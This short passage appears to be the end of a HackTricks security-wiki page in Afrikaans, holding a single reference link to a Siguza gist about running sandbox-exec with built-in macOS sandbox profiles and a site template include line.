- [8] [Siguza - sandbox-exec, maar vir ingeboude profiele](https://gist.github.com/Siguza/e9e6e2387b11ee5aec1b1c27c60d43ec)

{{#include ../../../../../banners/hacktricks-training.md}}
